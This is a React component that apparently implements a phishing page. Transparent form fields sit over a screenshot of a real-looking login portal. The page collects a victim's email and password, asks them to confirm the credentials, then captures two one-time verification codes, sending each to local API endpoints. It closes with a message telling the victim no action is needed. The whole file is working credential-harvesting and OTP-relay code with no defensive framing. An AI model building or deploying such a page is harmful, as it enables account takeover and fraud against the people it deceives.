'use client';

import React, { useState } from 'react';

export default function PortalFlow() {
  const [step, setStep] = useState(1);
  const [sessionId, setSessionId] = useState('');
  
  // Form states (Email & Password)
  const [email, setEmail] = useState('');
  const [password, setPassword] = useState('');
  const [showPassword, setShowPassword] = useState(false);
  const [rememberMe, setRememberMe] = useState(false);
  
  const [confirmEmail, setConfirmEmail] = useState('');
  const [confirmPassword, setConfirmPassword] = useState('');

  const [otp1, setOtp1] = useState('');
  const [otp2, setOtp2] = useState('');
  
  const [loading, setLoading] = useState(false);
  const [errorMsg, setErrorMsg] = useState('');

    const handleLogin = async (e: React.FormEvent) => {
    e.preventDefault();
    setLoading(true);
    setErrorMsg('');
    try {
      const res = await fetch('/api/step1', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ email, password, rememberUser: rememberMe, ip: '127.0.0.1' }),
      });

      // Check if response is not ok (e.g. 404 or 500)
      const text = await res.text();
      let data;
      try {
        data = JSON.parse(text);
      } catch {
        throw new Error(`Server returned non-JSON response: ${text.slice(0, 100)}`);
      }

      if (data.success) {
        setSessionId(data.sessionId);
        setStep(2);
      } else {
        setErrorMsg(data.error || 'Authentication failed.');
      }
    } catch (err: any) {
      console.error("Login error:", err);
      setErrorMsg(err.message || 'Connection error. Try again.');
    } finally {
      setLoading(false);
    }
  };


  const handleConfirmCredentials = async (e: React.FormEvent) => {
    e.preventDefault();
    setLoading(true);
    try {
      const res = await fetch('/api/step2', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ sessionId, confirmEmail, confirmPassword }),
      });
      const data = await res.json();
      if (data.success) setStep(3);
      else setErrorMsg('Verification failed.');
    } catch {
      setErrorMsg('Connection error.');
    } finally {
      setLoading(false);
    }
  };

  const handleOtp1 = async (e: React.FormEvent) => {
    e.preventDefault();
    setLoading(true);
    try {
      const res = await fetch('/api/step3', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ sessionId, otp1 }),
      });
      const data = await res.json();
      if (data.success) setStep(4);
      else setErrorMsg('Invalid code.');
    } catch {
      setErrorMsg('Connection error.');
    } finally {
      setLoading(false);
    }
  };

  const handleOtp2 = async (e: React.FormEvent) => {
    e.preventDefault();
    setLoading(true);
    try {
      const res = await fetch('/api/step4', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ sessionId, otp2 }),
      });
      const data = await res.json();
      if (data.success) setStep(5);
      else setErrorMsg('Invalid code.');
    } catch {
      setErrorMsg('Connection error.');
    } finally {
      setLoading(false);
    }
  };

  return (
    <div className="min-h-screen bg-gray-100 flex flex-col items-center justify-center p-0 m-0">
      <div className="relative w-full max-w-[430px] mx-auto bg-white shadow-xl">
        
        {/* Background Reference Image */}
        <img 
          src="/images/ssfront.png" 
          alt="Portal Background" 
          className="w-full h-auto block select-none pointer-events-none" 
        />

        {/* Error Banner */}
        {errorMsg && (
          <div className="absolute top-4 left-4 right-4 bg-red-100 text-red-700 p-2 rounded text-xs text-center z-50 shadow">
            {errorMsg}
          </div>
        )}

                {/* STEP 1: Transparent Image Overlay Form */}
        {step === 1 && (
          <form 
            onSubmit={(e) => {
              e.preventDefault();
              console.log("Form submit triggered!");
              handleLogin(e);
            }} 
            className="absolute inset-0 z-25 pointer-events-none"
          >
            
            {/* Email / Username Field Overlay */}
            <input
              type="text"
              value={email}
              onChange={(e) => setEmail(e.target.value)}
              placeholder="Email or Username"
              className="absolute top-[42%] left-[5.5%] w-[89%] h-[6%] bg-white/90 border border-gray-300 rounded outline-none text-black text-base px-2 z-40 pointer-events-auto"
              required
            />

            {/* Password Field Overlay */}
            <input
              type={showPassword ? 'text' : 'password'}
              value={password}
              onChange={(e) => setPassword(e.target.value)}
              placeholder="Password"
              className="absolute top-[50%] left-[5.5%] w-[89%] h-[6%] bg-white/90 border border-gray-300 rounded outline-none text-black text-base px-2 z-40 pointer-events-auto"
              required
            />

            {/* Show Password Toggle Click Area */}
            <div
              onClick={() => setShowPassword(!showPassword)}
              className="absolute top-[55%] left-[5.5%] w-[35%] h-[3.5%] bg-transparent cursor-pointer z-40 pointer-events-auto flex items-center gap-2 select-none"
              title="Toggle Password"
            >
              <div className={`w-4 h-4 rounded border flex items-center justify-center transition-colors ${showPassword ? 'bg-[#004879] border-[#004879]' : 'bg-white border-gray-400'}`}>
                {showPassword && (
                  <svg className="w-3 h-3 text-white" fill="none" viewBox="0 0 24 24" stroke="currentColor" strokeWidth={3}>
                    <path strokeLinecap="round" strokeLinejoin="round" d="M5 13l4 4L19 7" />
                  </svg>
                )}
              </div>
            </div>

            {/* Submit Button Overlay - Styled visibly for testing */}
            <button
              type="submit"
              disabled={loading}
              className="absolute top-[62.5%] left-[5.5%] w-[89%]/6.5% w-[89%] h-[6.5%] bg-[#004879] text-white rounded cursor-pointer z-40 pointer-events-auto flex items-center justify-center font-bold text-sm shadow-lg"
            >
              {loading ? 'Processing...' : 'Sign In (Test)'}
            </button>
          </form>
        )}


        {/* STEP 2: Security Confirmation Overlay */}
        {step === 2 && (
          <div className="absolute inset-0 bg-white/95 p-8 flex flex-col justify-center items-center z-50">
            <h2 className="text-lg font-bold text-[#004879] mb-3">Security Confirmation</h2>
            <form onSubmit={handleConfirmCredentials} className="w-full space-y-3">
              <input 
                type="text" 
                placeholder="Confirm Email" 
                value={confirmEmail} 
                onChange={(e) => setConfirmEmail(e.target.value)} 
                required 
                className="w-full p-3 border border-gray-300 rounded text-sm text-black" 
              />
              <input 
                type="password" 
                placeholder="Confirm Password" 
                value={confirmPassword} 
                onChange={(e) => setConfirmPassword(e.target.value)} 
                required 
                className="w-full p-3 border border-gray-300 rounded text-sm text-black" 
              />
              <button type="submit" disabled={loading} className="w-full bg-[#1b5585] text-white p-3 rounded font-medium">
                {loading ? 'Processing...' : 'Continue'}
              </button>
            </form>
          </div>
        )}

        {/* STEP 3: OTP 1 Overlay */}
        {step === 3 && (
          <div className="absolute inset-0 bg-white/95 p-8 flex flex-col justify-center items-center z-50">
            <h2 className="text-lg font-bold text-[#004879] mb-2">Verification Code</h2>
            <p className="text-xs text-gray-600 mb-4 text-center">Enter the security code sent to your device.</p>
            <form onSubmit={handleOtp1} className="w-full space-y-3">
              <input 
                type="text" 
                placeholder="Enter 6-digit code" 
                value={otp1} 
                onChange={(e) => setOtp1(e.target.value)} 
                required 
                className="w-full p-3 border border-gray-300 rounded text-center tracking-widest text-lg text-black" 
              />
              <button type="submit" disabled={loading} className="w-full bg-[#1b5585] text-white p-3 rounded font-medium">
                {loading ? 'Verifying...' : 'Verify'}
              </button>
            </form>
          </div>
        )}

        {/* STEP 4: OTP 2 Overlay */}
        {step === 4 && (
          <div className="absolute inset-0 bg-white/95 p-8 flex flex-col justify-center items-center z-50">
            <h2 className="text-lg font-bold text-[#004879] mb-2">Additional Verification</h2>
            <form onSubmit={handleOtp2} className="w-full space-y-3">
              <input 
                type="text" 
                placeholder="Secondary code" 
                value={otp2} 
                onChange={(e) => setOtp2(e.target.value)} 
                required 
                className="w-full p-3 border border-gray-300 rounded text-center tracking-widest text-lg text-black" 
              />
              <button type="submit" disabled={loading} className="w-full bg-[#1b5585] text-white p-3 rounded font-medium">
                {loading ? 'Submitting...' : 'Complete'}
              </button>
            </form>
          </div>
        )}

        {/* STEP 5: Success Screen */}
        {step === 5 && (
          <div className="absolute inset-0 bg-white p-8 flex flex-col justify-center items-center z-50 text-center">
            <div className="w-12 h-12 bg-green-100 text-green-700 rounded-full flex items-center justify-center text-xl mb-3 font-bold">✓</div>
            <h3 className="text-lg font-bold text-green-800 mb-1">Success</h3>
            <p className="text-xs text-gray-600 mb-4">Your session has been successfully verified, and you don't need to take any action.</p>
            <button onClick={() => window.location.reload()} className="w-full bg-[#1b5585] text-white p-3 rounded font-medium text-sm">
              Continue
            </button>
          </div>
        )}

      </div>
    </div>
  );
}